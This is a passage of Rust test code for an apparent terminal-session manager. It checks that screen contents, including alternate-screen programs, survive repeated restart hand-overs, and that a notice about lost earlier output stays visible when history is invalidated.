    let screen_1 = wait_for_text(&first, "PRIMARY-READY-1");
    assert!(screen_1.contains("PRIMARY-ROW-15"), "{screen_1}");
    assert!(screen_1.contains("PRIMARY-ROW-30"), "{screen_1}");
    assert!(!screen_1.contains("Earlier terminal output was not kept"));
    first.preserve_for_restart().unwrap();

    let socket = crate::terminal::holder::socket(&paths.directory.join("holders"), source.id);
    // First restart hand-over: full primary screen survives intact.
    let second =
        TerminalHandle::spawn(source.clone(), config_for(Some(socket.clone())), |_| {}).unwrap();
    let after_1 = wait_for_text(&second, "PRIMARY-READY-1");
    assert_eq!(after_1, screen_1);
    assert!(!after_1.contains("Earlier terminal output was not kept"));

    // Print more output, then perform a second consecutive restart hand-over.
    second.input(b"next\n".to_vec()).unwrap();
    let screen_2 = wait_for_text(&second, "PRIMARY-READY-2");
    assert!(screen_2.contains("PRIMARY-ROW-35"), "{screen_2}");
    second.preserve_for_restart().unwrap();

    let third =
        TerminalHandle::spawn(source.clone(), config_for(Some(socket.clone())), |_| {}).unwrap();
    let after_2 = wait_for_text(&third, "PRIMARY-READY-2");
    assert_eq!(after_2, screen_2);
    assert!(!after_2.contains("Earlier terminal output was not kept"));

    // Enter a full-screen alternate-screen program and survive a third hand-over.
    third.input(b"alt\n".to_vec()).unwrap();
    let alt_before = wait_for_text(&third, "FULLSCREEN-STATUS-READY");
    assert!(alt_before.contains("FULLSCREEN-LINE-01"), "{alt_before}");
    assert!(alt_before.contains("FULLSCREEN-LINE-23"), "{alt_before}");
    third.preserve_for_restart().unwrap();

    let fourth = TerminalHandle::spawn(source, config_for(Some(socket)), |_| {}).unwrap();
    let alt_after = wait_for_text(&fourth, "FULLSCREEN-STATUS-READY");
    assert_eq!(alt_after, alt_before);
    assert!(!alt_after.contains("Earlier terminal output was not kept"));

    // Leaving the alternate screen still reveals the preserved primary screen.
    fourth.input(b"leave\n".to_vec()).unwrap();
    let restored = wait_for_text(&fourth, "PRIMARY-RESTORED");
    assert!(restored.contains("PRIMARY-READY-2"), "{restored}");
    fourth.shutdown().unwrap();
}

#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn repeated_screen_loss_keeps_notice_visible_every_time() {
    use ghostty_vt::{
        TerminalOptions,
        terminal::{Point, PointCoordinate},
    };

    const NOTICE: &str = "Earlier terminal output was not kept when cagents restarted.";
    let visible_rows = |terminal: &Terminal<'_>| -> Vec<String> {
        let cols = terminal.cols().unwrap();
        let rows = terminal.rows().unwrap();
        let mut buffer = ['\0'; 16];
        (0..u32::from(rows))
            .map(|y| {
                let mut line = String::new();
                for x in 0..cols {
                    match terminal
                        .grid_ref(Point::Active(PointCoordinate { x, y }))
                        .unwrap()
                        .graphemes(&mut buffer)
                    {
                        Ok(0) | Err(_) => line.push(' '),
                        Ok(count) => line.extend(&buffer[..count]),
                    }
                }
                line.trim_end().to_owned()
            })
            .collect()
    };

    // 1. Direct marker placement when the holder sends an empty screen (first
    // loss), a retained earlier fragment (second/third loss, as from an older
    // holder), or a full carried screen followed by a gap.
    for (retained, fresh) in [
        (Vec::new(), b"218\r\n".as_slice()),
        (b"218\r\n".to_vec(), b"416\r\n".as_slice()),
        (b"218\r\n416\r\n".to_vec(), b"591\r\n".as_slice()),
        (b"218".to_vec(), b"416\r\n".as_slice()),
        // Scroll region with cursor below bottom margin (tmux/vim status bar):
        // trailing \r\n must scroll rather than leave cursor over the notice.
        (
            b"\x1b[1;9r\x1b[10;5Hstatus".to_vec(),
            b"AFTER-GAP\r\n".as_slice(),
        ),
        // Left/right margins (DECLRMM): must not squeeze notice into narrow box.
        (
            b"\x1b[?69h\x1b[3;9s\x1b[1;3Hbox".to_vec(),
            b"AFTER-LR\r\n".as_slice(),
        ),
        // DEC Special Graphics charset + SO: notice must render in ASCII.
        (b"\x1b(0\x0eqqq".to_vec(), b"AFTER-CHARSET\r\n".as_slice()),
        // Alternate screen with auto-wrap disabled: notice must remain intact.
        (
            b"\x1b[?1049h\x1b[?7l\x1b[5;1Halt".to_vec(),
            b"AFTER-ALT\r\n".as_slice(),
        ),
    ] {
        let mut term = Terminal::new(TerminalOptions {
            cols: 80,
            rows: 10,
            max_scrollback: 1024,
        })
        .unwrap();
        term.vt_write(&retained);
        lost_output_marker(&mut term, !retained.is_empty()).unwrap();
        term.vt_write(fresh);
        let active = visible_rows(&term);
        assert!(
            active.iter().any(|row| row.contains(NOTICE)),
            "lost-output notice missing from visible screen for retained={:?}: {active:?}",
            String::from_utf8_lossy(&retained)
        );
        let fresh_line = std::str::from_utf8(fresh).unwrap().trim();
        assert!(
            active.iter().any(|row| row.contains(fresh_line)),
            "fresh output {fresh_line:?} missing: {active:?}"
        );
    }

    let mut full = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 10,
        max_scrollback: 1024,
    })
    .unwrap();
    for index in 1..=10 {
        full.vt_write(format!("CARRIED-ROW-{index:02}\r\n").as_bytes());
    }
    let carried = carry::screen(&mut full, holder::MAX_SCREEN).unwrap();
    let mut recovered = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 10,
        max_scrollback: 1024,
    })
    .unwrap();
    recovered.vt_write(&carried);
    lost_output_marker(&mut recovered, true).unwrap();
    recovered.vt_write(b"AFTER-GAP\r\n");
    let active = visible_rows(&recovered);
    assert!(
        active.iter().any(|row| row.contains(NOTICE)),
        "lost-output notice missing after carried screen: {active:?}"
    );
    assert!(
        active.iter().any(|row| row.contains("AFTER-GAP")),
        "post-gap output missing: {active:?}"
    );

    // 2. End-to-end across two real restart hand-overs where history is
    // unavailable on both restarts.
    if isolated_retirement_worker_case() {
        return;
    }
    let proof = retirement_test_proof();
    let paths = crate::daemon::RuntimePaths::discover().unwrap();
    let _lease = crate::daemon::HostLease::acquire(&paths, &proof).unwrap();
    let mut source = shell_session(
        "printf 'LOSS-FIRST\\n'; read cmd; printf 'LOSS-SECOND\\n'; read cmd; printf 'LOSS-THIRD\\n'; read cmd",
    );
    source.continuity = crate::model::TerminalContinuity::DetachedSameBoot {
        host_session_id: proof.host_session_id.clone(),
        boot_id: proof.boot_id.clone(),
        host_incarnation: proof.host_incarnation.clone(),
    };
    let recovery = crate::terminal::holder::Recovery {
        source: source.clone(),
        previous_sources: Vec::new(),
        relaunches: Vec::new(),
        options: crate::terminal::TerminalSpawnOptions::default(),
        execution_environment: None,
        execution_recipe: None,
        archived_history: None,
        launched_ceiling: None,
    };
    let config_for = |adoption| TerminalConfig {
        adoption,
        holder_recovery: Some(recovery.clone()),
        ..TerminalConfig::default()
    };

    let first = TerminalHandle::spawn(source.clone(), config_for(None), |_| {}).unwrap();
    wait_for_text(&first, "LOSS-FIRST");
    first.preserve_for_restart().unwrap();

    let socket = crate::terminal::holder::socket(&paths.directory.join("holders"), source.id);
    // Peek at the shared history handle via a parked preparation so we can
    // force genuine history loss before each adoption.
    let (_commands_tx, commands_rx) = command_channel(4);
    let (events_tx, _) = crossbeam_channel::unbounded();
    let published = Arc::new(PublishedState::new(false, Arc::new(|_| {})));
    let prepared = Worker::prepare(
        source.clone(),
        config_for(Some(socket.clone())),
        None,
        commands_rx,
        events_tx,
        published,
        true,
    )
    .unwrap();
    let history = match (&prepared.crash_history, &prepared.pending_crash_history) {
        (Some(recorder), _) => Arc::clone(recorder.history()),
        (
            None,
            Some(DeferredCrashHistory::Adopt(history) | DeferredCrashHistory::Rebase(history)),
        ) => Arc::clone(history),
        (None, None) => panic!("registered holder must provide crash history"),
    };
    drop(prepared);

    // First genuine loss: notice must be visible on screen.
    history.invalidate();
    let second =
        TerminalHandle::spawn(source.clone(), config_for(Some(socket.clone())), |_| {}).unwrap();
    let screen_loss_1 = wait_for_text(&second, NOTICE);
    assert!(screen_loss_1.contains(NOTICE), "{screen_loss_1}");
    second.input(b"step2\n".to_vec()).unwrap();
    wait_for_text(&second, "LOSS-SECOND");
    second.preserve_for_restart().unwrap();

    // Second genuine loss: notice must still be visible on screen.
    history.invalidate();
    let third = TerminalHandle::spawn(source, config_for(Some(socket)), |_| {}).unwrap();
    let screen_loss_2 = wait_for_text(&third, NOTICE);
    assert!(screen_loss_2.contains(NOTICE), "{screen_loss_2}");
    third.input(b"step3\n".to_vec()).unwrap();
    let screen_after = wait_for_text(&third, "LOSS-THIRD");
    assert!(screen_after.contains(NOTICE), "{screen_after}");
    third.shutdown().unwrap();
}
